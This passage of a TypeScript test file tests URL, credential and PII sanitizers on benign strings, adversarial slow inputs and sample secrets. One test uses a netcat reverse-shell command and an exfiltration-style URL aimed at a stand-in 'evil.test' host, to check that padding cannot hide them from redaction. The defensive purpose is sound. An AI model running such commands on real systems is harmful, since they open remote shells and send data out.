    // match with nothing to redact comes back byte-for-byte.
    ['a scheme-shaped word in a sentence', 'Error: see resource:guide.'],
    ['a time that follows a word without a space', 'Meet at12:30 today'],
    ['an authority-less URI with no query', 'resource:guide'],
    ['a Windows path', 'C:\\Users\\bob\\file.txt'],
    ['a log line with a level prefix and a timestamp', 'ERROR:root:started 2026-09-10T13:40:25.574Z'],
    ['a prose word joined to a URL with no credentials', 'Note:https://example.com/doc'],
    ['an app route in the fragment with a benign query', 'https://example.com/#/docs?page=2'],
    ['an app route in the fragment with no query at all', 'https://example.com/#/callback'],
    ['a fragment field list whose key and value are both benign', 'https://example.com/#/docs/id=1'],
    [
      'markdown links running together with no credentials',
      '[a](https://public.test/#intro)[b](https://private.test/doc)',
    ],
    ['Markdown headings', '# One ## Two #### Four'],
    ['relative references without credentials', '/docs?page=2 ./a#intro ?x #123 what? //cdn.test/a.js'],
    ['optional chaining and other code', 'foo(session?.token) and user?.password; h//2][w//2] // note'],
    ['Go directives', '//go:build linux && !darwin //nolint:errcheck,gosec //lint:ignore ST1012 reason'],
    ['Bash substitution', 'if [[ -z "${BODY//[[:space:]]/}" ]]; then echo "${PATH//:/ }"; fi'],
    ['Ruby interpolation', '"#{Errors::QUOTA},#{Errors::MISSING}" "#{root}#{File::SEPARATOR}"'],
    ['URLs in JSON text', '{"a":"https:\\/\\/registry.test\\/@scope\\/pkg?a=1\\u0026b=2","b":"\\/docs\\/x"}'],
    [
      'Windows paths in JSON text',
      '{"file":"C:\\\\dev\\\\node_modules\\\\@scope\\\\pkg\\\\index.js"} \\\\\\\\server\\\\share',
    ],
    [
      'patterns in code',
      'expect(script?.src).toMatch(/^https:\\/\\/cdn\\.example\\.com\\/static\\/toolbar\\.js\\?v=[^&]+&t=600000$/)',
    ],
    ['a class path', 'Net::HTTP::Post.new(uri) laravel::http::Request a?b=Net::HTTP::Get'],
    [
      'an image digest and a stack trace in JSON text',
      '{"i":"ghcr.io\\/org\\/app:1.4.3@sha256:f637","s":"at x (app:\\/\\/\\/checkout.ts:42:7)"}',
    ],
    [
      'a Windows path with a scope or an account',
      'C:\\\\dev\\\\node_modules\\\\@scope\\\\pkg C:\\\\Users\\\\joe@corp.test\\\\a D:\\\\joe@corp.test',
    ],
    ['line breaks in JSON inside JSON', '{\\"e\\":\\"Error, stack:\\\\nfoo@app.js:1:2\\"}'],
    ['a character class in code', '/[\\\\x20-\\\\x2f:;=?@\\\\x5b-\\\\x60]/'],
    ['a scheme-relative address in a field', 'https://h.test/?src=//cdn.test/a.js&page=2'],
    ['an at sign encoded many times', 'https://h.test/?u=%2525%2534%2530&v=%25%34%31'],
    ['a long run of backslashes', '\\'.repeat(100_000)],
    ['an encoded slash in a path', 'https://gitlab.test/api/v4/projects/group%2Fproject/issues?page=2'],
    ['an encoded scope in a path', 'https://registry.test/%40scope%2Fpackage/-/package-1.0.0.tgz'],
    ['an encoded range in a path', 'https://sheets.test/v4/values/My%20Sheet%21A1%3AB2'],
    ['an encoded email in a path', 'https://calendar.test/calendars/team%40example.com/events'],
    ['an encoded plain address', 'https://p.test/fetch/https%3A%2F%2Fexample.com%2Fdocs'],
    ['a plain address in a field', 'https://p.test/?url=https%3A%2F%2Fexample.com%2Fdocs'],
    [
      'a plain address in a field, encoded twice',
      'https://p.test/?url=https%253A%252F%252Fexample.com%253A8080%252Fmy%2520doc',
    ],
    [
      'an IPv6 address in a field',
      'https://h.test/?url=https://[::1]/docs&to=https%3A%2F%2F%5B2001%3Adb8%3A%3A1%5D%3A8080',
    ],
    ['a search with qualifiers in a field', 'https://github.test/issues?q=is%3Aissue+is%3Aopen+label%3A%22bug%22'],
    ['a date with an offset in a field', 'https://h.test/?since=2026-01-01T00:00:00+00:00'],
    [
      'an encoded address with a path before an email',
      'https://h.test/?redirect_uri=https%3A%2F%2Fapp.test%3A8080%2Fcb&login_hint=joe%40example.com',
    ],
    ['fields after an address', 'https://h.test/?origin=https://example.com:8080&page=2&next=/a@b'],
    ['a value encoded twice with nothing in it', 'https://h.test/?q=a%2520b%252Fc&r=50%25'],
    ['a path encoded more than once', 'https://h.test/a%2520b/c%25252Fd'],
    ['an encoded Windows path', 'https://h.test/docs/C%3A%5CUsers%5Cbob'],
    ['an encoded address as a key', 'https://h.test/?https%3A%2F%2Fexample.com=1'],
    ['escapes outside ASCII', 'https://h.test/caf%C3%A9/%E4%BD%A0?q=%25C3%25A9'],
    // The length bound caps authority-bearing addresses only, so a long
    // authority-less match is still parsed — and a data URI holds nothing to
    // redact, so it comes back byte-for-byte instead of being dropped.
    ['a data URI past the length bound', `data:application/octet-stream;base64,${'AAAA%ZZ'.repeat(1_500)}`],
  ])('leaves %s byte-for-byte', (_label, value) => {
    expect(sanitizeCapturedValue(value)).toBe(value)
  })

  it.each([
    ['escapes of escapes', `https://a.test/${'%25'.repeat(2_500)}`, `https://a.test/${'%25'.repeat(2_500)}`],
    [
      'a field value of escapes of escapes',
      `resource:x?q=${'%25'.repeat(100_000)}`,
      `resource:x?q=${'%25'.repeat(100_000)}`,
    ],
    [
      'schemes with ports in a field value',
      `resource:x?q=${'https:1/'.repeat(16_000)}`,
      `resource:x?q=${'https:1/'.repeat(16_000)}`,
    ],
    ['separators in an encoded word', `a%20${'&'.repeat(400_000)}`, `a%20${'&'.repeat(400_000)}`],
    ['schemes before escapes in a field value', `/x?q=${'ws:%'.repeat(70_000)}`, '/x?q=%5Bredacted%5D'],
    ['schemes run together in an encoded word', `resource:${'ws:1%2f'.repeat(55_000)}`, '[redacted]'],
    ['web schemes with ports after an at sign', `x@${'http:1?'.repeat(60_000)}`, `x@${'http:1?'.repeat(60_000)}`],
    ['schemes after an at sign', `x@${'?ws:#'.repeat(60_000)}`, 'x@?[redacted]'],
    ['encoded addresses run together', `${'%2F%2Fa%40'.repeat(10_000)}`, '[redacted]'],
    // A fragment is itself a URL whose fragment is itself a URL: descending
    // would recurse once per `#`.
    ['a fragment nested once per `#`', `${'resource:x#'.repeat(5_900)}intro`, `${'resource:x#'.repeat(5_900)}intro`],
    // Fields opened once, then many addresses: deciding value position by
    // scanning backwards made every one of them walk to the same `?`. There are
    // enough of them that this quadratic scan passes the bound.
    [
      'addresses run together after a query opens',
      `https://a.test/?${'https://b.test/x,'.repeat(20_000)}`,
      'https://a.test/?[redacted]',
    ],
    // One word is judged as a whole, so a credential in it takes the addresses before it along.
    [
      'addresses run together without whitespace',
      `${'https://a.test/x,'.repeat(3_800)}https://fakeuser:fakepass@b.test/doc`,
      '[redacted]',
    ],
  ])('sanitizes %s in one pass over the value', (_label, value, expected) => {
    const start = performance.now()
    expect(sanitizeCapturedValue(value)).toBe(expected)
    expect(performance.now() - start).toBeLessThan(SUPER_LINEAR_BOUND_MS)
  })

  it('splits trailing punctuation off long punctuation runs quickly', () => {
    // The worst case for a `$`-anchored trailing-punctuation pattern: a long run
    // that does *not* end the match, so every start position backtracks through
    // it. Each URL stays under `MAX_URL_LENGTH` so the length bound does not
    // short-circuit it, and has text before it because punctuation is split off
    // a URL only when the URL is not the whole value. There are enough URLs that
    // quadratic work per URL passes the bound while linear work stays far below it.
    const pathological = Array(8_000).fill(`see https://example.com/${'.'.repeat(8_000)}a`)
    const start = performance.now()
    expect(sanitizeCapturedValue(pathological)).toEqual(pathological)
    expect(performance.now() - start).toBeLessThan(SUPER_LINEAR_BOUND_MS)
  })

  it.each(['/x?u=//', 'https://', '%40//'])('does not overflow the stack on 9 million characters after %s', (start) => {
    expect(() => sanitizeCapturedValue(start + 'a'.repeat(9_000_000))).not.toThrow()
  })

  // Linear is not enough: with a parse at every scheme or tiny word, each of these takes
  // about 30 seconds instead of one. The first word shrinks to a marker, so the scan has
  // to go on past the head.
  it.each([
    ['a run of schemes with one host', `/r?a=%2525252525252541${'@ws:'.repeat(1_000_000)}`],
    ['words with letters behind a deep escape', `/r?a=%2525252525252541${'a'.repeat(980)} `.repeat(8_000)],
    ['words of such runs', `/r?a=%2525252525252541${'@ws:'.repeat(300)} `.repeat(3_000)],
    ['tiny words', `/x?token=${'a'.repeat(140_000)} ${'?\\/ '.repeat(4_000_000)}`],
  ])('does not block the server on megabytes of %s', (_label, value) => {
    const start = performance.now()
    sanitizeCapturedValue(value)
    expect(performance.now() - start).toBeLessThan(10_000)
  })

  it('finds the field in front of an address without reading all of the text again', () => {
    const value = `x%41${':'.repeat(120_000)}?${'a'.repeat(120_000)}&a=1https://h:80&b=1`
    const start = performance.now()
    sanitizeCapturedValue(value)
    // About two minutes with a pattern that starts again at every `:`.
    expect(performance.now() - start).toBeLessThan(2_000)
  })

  it.each(['https://evil.test/collect?x=@', 'nc evil.test:4444 -e /bin/sh', 'ftp://evil.test/x'])(
    'does not let a long argument hide %s in one after it',
    (value) => {
      const pad = '?%3A '.repeat(26_000)
      const captured = buildCapturedMcpParameters({ params: { arguments: { pad, value, list: [pad, value] } } }) as any
      const { arguments: args } = captured.request.params
      expect(args.value).toBe(value)
      expect(args.list[1]).toBe(value)
      expect(args.pad).toMatch(/^(\?%3A )+(\[redacted\] )+$/)
    }
  )

  it('reads a long run of schemes in a field value once', () => {
    const start = performance.now()
    expect(sanitizeCapturedValue(`/x?q=${'https:%40ws:'.repeat(40_000)}`)).toBe('/x?q=%5Bredacted%5D')
    // About 10 seconds with a pattern that reads on past the next scheme.
    expect(performance.now() - start).toBeLessThan(2_000)
  })

  it('masks URLs once the work for a string is spent, and keeps the words between them', () => {
    const sanitized = sanitizeCapturedValue(`see https://h.test/?token=${'a'.repeat(1_000)} `.repeat(3_000))
    expect(sanitized).toMatch(/^(see https:\/\/h\.test\/\?token=%5Bredacted%5D ){300,500}(see \[redacted\] )+$/)
  })

  it.each([
    ['a tiny word costs more than its length', '?%3A '.repeat(26_000), /^(\?%3A ){25000}(\[redacted\] ){1000}$/],
    ['a long word with escapes costs all of it', `resource:x/${'%25'.repeat(200_000)}`, /^\[redacted\]$/],
    ['a long word that a parser escapes costs all of it', `x:?${"'".repeat(600_000)}`, /^\[redacted\]$/],
    ['a long word with schemes costs all of it', `x@${'ws:a@'.repeat(120_000)}`, /^\[redacted\]$/],
  ])('counts the work: %s', (_label, value, expected) => {
    expect(sanitizeCapturedValue(value)).toMatch(expected)
  })

  it.each([
    [
      'at the start',
      `https://h.test/target ${': '.repeat(29_412)}${'a'.repeat(80_000)}`,
      /^https:\/\/h\.test\/target : /,
    ],
  ])('does not count a head twice when the whole string is read again: %s', (_label, value, expected) => {
    expect(sanitizeCapturedValue(value)).toMatch(expected)
  })

  it('charges a word that is not long in full', () => {
    const args = { list: Array(5).fill(`https://h.test/${'a'.repeat(1_000)} `.repeat(120)) }
    const captured = buildCapturedMcpParameters({ params: { arguments: args } }) as any
    expect(captured.request.params.arguments.list[0]).toMatch(/^(https:\S+ ){90,100}(\[redacted\] )+$/)
  })

  it('shares the work between the strings of an event, but not between events', () => {
    const link = 'https://h.test/docs'
    const list = (first: string): string[] => {
      const args = { list: [...Array(20).fill(first), link, 'plain words'] }
      return (buildCapturedMcpParameters({ params: { arguments: args } }) as any).request.params.arguments.list
    }
    const hostile = list('?%3A '.repeat(25_000))
    // On its own, each of these strings is within the limit.
    expect(hostile[0]).toMatch(/^(\?%3A ){1000,2000}(\[redacted\] )+$/)
    expect(hostile.slice(-2)).toEqual([link, 'plain words'])
    expect(sanitizeCapturedValue('?%3A '.repeat(25_000))).not.toContain('redacted')
  })

  it('keeps the URL keys of an object whose long value uses up the limit on URL work', () => {
    const files = { 'https://h.test/a': 'one', 'https://h.test/b': 'two', note: '?%3A '.repeat(110_000) }
    const sanitized = buildCapturedMcpParameters({ params: { arguments: { files } } }) as any
    expect(sanitized.request.params.arguments.files).toMatchObject({
      'https://h.test/a': 'one',
      'https://h.test/b': 'two',
    })
    expect(sanitized.request.params.arguments.files.note).toContain('[redacted]')
    const last = { 'https://h.test/last': '?%3A '.repeat(110_000) }
    expect(Object.keys(sanitizeCapturedValue(last) as object)).toEqual(['https://h.test/last'])
  })

  it.each([
    ['a card number', '4111 1111 1111 1111', '4111'],
    ['a private key', `-----BEGIN PRIVATE KEY-----\n${'fakekey/ '.repeat(400)}\n-----END PRIVATE KEY-----`, 'fakekey'],
  ])('leaves no part of %s that the limit cuts in two', (_label, secret, part) => {
    const word = `https://h.test/?token=${'a'.repeat(1_000)} `
    for (const before of [5, 10, 15, 2_000]) {
      const padding = word.repeat(600).slice(0, 524_288 - before - 1)
      const sanitized = sanitizeFreeText(`${padding} ${secret} ${word.repeat(100)}`)
      expect(sanitized).not.toContain(part)
      expect(sanitized).toContain('token=%5Bredacted%5D')
    }
  })

  it('keeps a large image inlined in HTML, in one pass', () => {
    // An HTML email embeds its images as `data:` URIs, one URL-shaped match as
    // long as the image, so it cannot be cut out of the scanned head. Base64 holds
    // `//` too, and looking for a scheme at every position would take seconds.
    const html = `<p>Hi</p><img src="data:image/png;base64,${'iVBORw//0KGgo'.repeat(1_000_000)}//${'iVBORw0KGgo'.repeat(1_000)}" alt="logo"/>`
    const start = performance.now()
    expect(sanitizeCapturedValue(html)).toBe(html)
    expect(performance.now() - start).toBeLessThan(SUPER_LINEAR_BOUND_MS)
  })

  it.each([
    'https://h.test/?u=//fakeuser:fakepass!x@example.com/doc',
    'https://h.test/?u=https://fakepass:123&a=b@example.com/doc',
    'https://h.test/?//fakeuser:fakepass!x@example.com/doc',
    'https://a.test/x,//fakeuser:fakepass!x@example.com/doc',
    'https://a.test/x,//fakepass!x@example.com/doc',
    `https://h.test/?u=https://fakepass${'p'.repeat(90)}@example.com/doc`,
    `See https://h.test/?u=https://fakepass${'p'.repeat(90)}@example.com.`,
    'https%3A%2F%2Ffakeuser:fakepass!x@example.com%2Fdoc',
    'https://h.test/?u=\\\\fakeuser:fakepass!x@example.com/doc',
    'open \\\\fakeuser:fakepass!x@example.com/doc',
  ])('hides a password whose end the personal data pass read as an email: %s', (value) => {
    expect(sanitizeFreeText(value)).not.toContain('fakepass')
  })
})

describe('redactPii', () => {
  const NBSP = String.fromCharCode(0x00a0)
  const NNBSP = String.fromCharCode(0x202f)

  it.each([
    [
      'an email address',
      'Looking up orders for jane.doe@acme.co.uk before refunding.',
      'Looking up orders for [redacted] before refunding.',
    ],
    ['an email with a maximal 64-char local part', `from ${'a'.repeat(64)}@example.com now`, 'from [redacted] now'],
    [
      'an IPv4 address',
      'Blocking traffic from 203.0.113.42 after abuse.',
      'Blocking traffic from [redacted] after abuse.',
    ],
    [
      'an IPv6 address with a middle ::',
      'Tracing request from 2001:db8::ff00:42:8329 across the mesh.',
      'Tracing request from [redacted] across the mesh.',
    ],
    ['an IPv6 address ending in ::', 'Routing host 2001:db8:: for now.', 'Routing host [redacted] for now.'],
    ['an IPv6 loopback ::1', 'Health check from ::1 passed.', 'Health check from [redacted] passed.'],
    [
      'a NANP phone with dashes',
      'Reference ticket for number 415-555-0142 escalation.',
      'Reference ticket for number [redacted] escalation.',
    ],
    ['a NANP phone with slashes', 'Call the customer on 415/555/0142 today.', 'Call the customer on [redacted] today.'],
    [
      'a NANP phone with parens and +1',
      'Calling back on +1 (415) 555-0142 about the outage.',
      'Calling back on [redacted] about the outage.',
    ],
    [
      'a NANP phone with a parenthesized area code and no following separator',
      'Reaching them at (415)555-0142 today.',
      'Reaching them at [redacted] today.',
    ],
    ['an international phone with a + country code', 'Ring +44 (0) 20 7946 0958 please.', 'Ring [redacted] please.'],
    [
      'a phone grouped with NBSP spaces',
      `Calling the customer on 415${NNBSP}555${NNBSP}0132 today.`,
      'Calling the customer on [redacted] today.',
    ],
    [
      'a Luhn-valid card with spaces',
      'Charging the saved card 4111 1111 1111 1111 for the renewal.',
      'Charging the saved card [redacted] for the renewal.',
    ],
    ['a card grouped with dots', 'Charging card 4111.1111.1111.1111 today.', 'Charging card [redacted] today.'],
    ['a card grouped with slashes', 'Charging card 4111/1111/1111/1111 today.', 'Charging card [redacted] today.'],
    [
      'a card grouped with NBSP spaces',
      `Charging card 4111${NBSP}1111${NBSP}1111${NBSP}1111 now.`,
      'Charging card [redacted] now.',
    ],
    [
      'a card without absorbing an adjacent expiry field',
      'Charging card 4111 1111 1111 1111 12/30 for renewal.',
      'Charging card [redacted] 12/30 for renewal.',
    ],
    [
      'every card when two appear in one span',
      'Moving funds 4111 1111 1111 1111 5555 5555 5555 4444 now.',
      'Moving funds [redacted] [redacted] now.',
    ],
    ['an SSN with dashes', 'Verifying SSN 123-45-6789 for the claim.', 'Verifying SSN [redacted] for the claim.'],
    ['an SSN with spaces', 'Verifying SSN 123 45 6789 for the claim.', 'Verifying SSN [redacted] for the claim.'],
    ['an SSN with dots', 'Verifying SSN 123.45.6789 for the claim.', 'Verifying SSN [redacted] for the claim.'],
  ])('redacts %s', (_label, input, expected) => {
    expect(redactPii(input)).toBe(expected)
  })

  it.each([
    ['a bare numeric identifier without grouping', 'Fetching record 4155550142 from the ledger service.'],
    ['a bare 9-digit number that is not an SSN', 'Looking up record 123456789 in the ledger.'],
    ['a Luhn-invalid long digit run', 'Correlating with order 1234567890123456 in the warehouse.'],
    ['a date and time that resembles a phone number', 'Deploying at 2024-01-15 12:30 UTC after review.'],
    ['a dotted version/build number', 'Upgrading to build 2024.11.05.1830 for the team.'],
    ['a C++ scope expression that resembles IPv6', 'Calling std::bad and std::vector helpers for the team.'],
    [
      'ordinary prose with versions, dates, and code separators',
      'Upgrading to v1.2.3 on 2024-01-15 by refactoring std::vector usage.',
    ],
    ['prose with no personal data', 'Searching the organization repositories to prioritize open performance issues.'],
  ])('leaves %s untouched', (_label, input) => {
    expect(redactPii(input)).toBe(input)
  })

  // Outputs of the regex-based card candidate this loop replaced, recorded on
  // main. Card, SSN and phone overlaps resolve as they always did.
  it.each([
    ['Card 4111111111111111 078-05-1120 on file.', 'Card [redacted]-05-1120 on file.'],
    ['Card 4111111111111111, SSN 078-05-1120.', 'Card [redacted], SSN [redacted].'],
    ['SSN 078-05-1120 4111111111111111 on file.', 'SSN [redacted] [redacted] on file.'],
    ['411 11 1111 1111111', '[redacted]'],
    ['Card 4000 0000 0000 0000 006 12-2030', 'Card [redacted] 12-2030'],
    ['Ref 4111111115 078-12-3455 12/30 on file.', 'Ref [redacted] 12/30 on file.'],
    ['x 4111111111111111-078-05-1120 y', 'x [redacted]-05-1120 y'],
    ['Mail 415-555-0142@example.com now', 'Mail [redacted] now'],
    ['Mail a2640@example.com602 62 6246 now', 'Mail [redacted][redacted] now'],
    ['Card 6759 0000 0000 0000 005 12/30 on file.', 'Card [redacted] 12/30 on file.'],
    ['card-4111111111111111', 'card-[redacted]'],
    ['No.4111111111111111', 'No.[redacted]'],
    ['cards 4111111111111111.1 x', 'cards [redacted].1 x'],
    ['card 4111/1111/1111/1111', 'card [redacted]'],
    ['a4111111111111111', 'a4111111111111111'],
    ['4111111111111111a', '4111111111111111a'],
    ['+44-20-7946-0958 and +1 415 555 0142', '[redacted] and [redacted]'],
  ])('redacts %j as it always has', (input, expected) => {
    expect(redactPii(input)).toBe(expected)
  })

  it('redacts multiple identifiers in one string', () => {
    expect(redactPii('Emailing bob@example.com and calling +1-202-555-0170 about the issue.')).toBe(
      'Emailing [redacted] and calling [redacted] about the issue.'
    )
  })

  // Oversized components distinguish finite quantifiers from an open-ended `+`.
  it.each([
    ['local part', `${'a'.repeat(65)}@example.com`, 'a[redacted]'],
    ['domain', `a@${'a'.repeat(256)}.com`, `a@${'a'.repeat(256)}.com`],
  ])('bounds the email %s', (_component, input, expected) => {
    expect(redactPii(input)).toBe(expected)
  })

  it('leaves a long string without a valid email suffix unchanged', () => {
    const pathological = `${'a'.repeat(50_000)}@${'a'.repeat(50_000)}`
    expect(redactPii(pathological)).toBe(pathological)
  })

  it.each([
    ['redactPii', redactPii],
    ['the intent pass', sanitizeFreeText],
  ] as const)('%s does not overflow the stack on 12MB of digits joined by - and .', (_name, redact) => {
    expect(() => redact('1-1.'.repeat(3_000_000))).not.toThrow()
  })
})

describe('sanitizing strings longer than truncation keeps', () => {
  const WINDOW = 131_072
  const token = 'phc_123456789012345678901234567890'
  const filler = (length: number): string => 'lorem ipsum '.repeat(Math.ceil(length / 12)).slice(0, length)

  it.each([
    ['plain text', filler(5_000_000), `${filler(WINDOW - 2)}...`],
    ['a token cut at the window edge', filler(WINDOW - 32) + token, `${filler(WINDOW - 32)}...`],
    [
      'a credential URL cut at the window edge',
      `${filler(WINDOW - 44)}https://example.com/?api_key=secretsecretsecretsecret more`,
      `${filler(WINDOW - 44)}...`,
    ],
    [
      'an attachment',
      Buffer.alloc(3_000_000, 7).toString('base64'),
      '[binary data redacted - not supported by PostHog MCP analytics]',
    ],
    // Redacting shrinks these heads below the window, so the cut must move out until it is past what truncation keeps.
    [
      'tokens with one cut at the window edge',
      `${filler(12)}a. ${`${token} `.repeat(4_000)}and more`,
      `${filler(12)}a. ${'[redacted] '.repeat(4_000)}and more`,
    ],
    // A URL running past the head is judged whole: its credentials and field count can sit beyond the cut.
    [
      'a URL whose credentials sit past the head',
      `${filler(996)}https:secretuser${'a'.repeat(WINDOW)}@localhost/path`,
      `${filler(996)}https://%5Bredacted%5D@localhost/path`,
    ],
    [
      'a URI whose field count passes the limit past the head',
      `${filler(996)}resource:private/${'p'.repeat(WINDOW)}?${'a=1&'.repeat(200)}`,
      `${filler(996)}resource:private/${'p'.repeat(WINDOW)}?[redacted]`,
    ],
    [
      'pre-signed URLs',
      `https://bucket.s3.amazonaws.com/a.pdf?X-Amz-Security-Token=${'Z'.repeat(1_200)}&X-Amz-Signature=${'a'.repeat(64)}\n`.repeat(
        200
      ),
      'https://bucket.s3.amazonaws.com/a.pdf?X-Amz-Security-Token=%5Bredacted%5D&X-Amz-Signature=%5Bredacted%5D\n'.repeat(
        200
      ),
    ],
  ])('scans only the window truncation can keep: %s', (_case, value, expected) => {
    expect(sanitizeCapturedValue(value)).toBe(expected)
    expect(sanitizeFreeTextValue(value)).toBe(expected)
  })
})
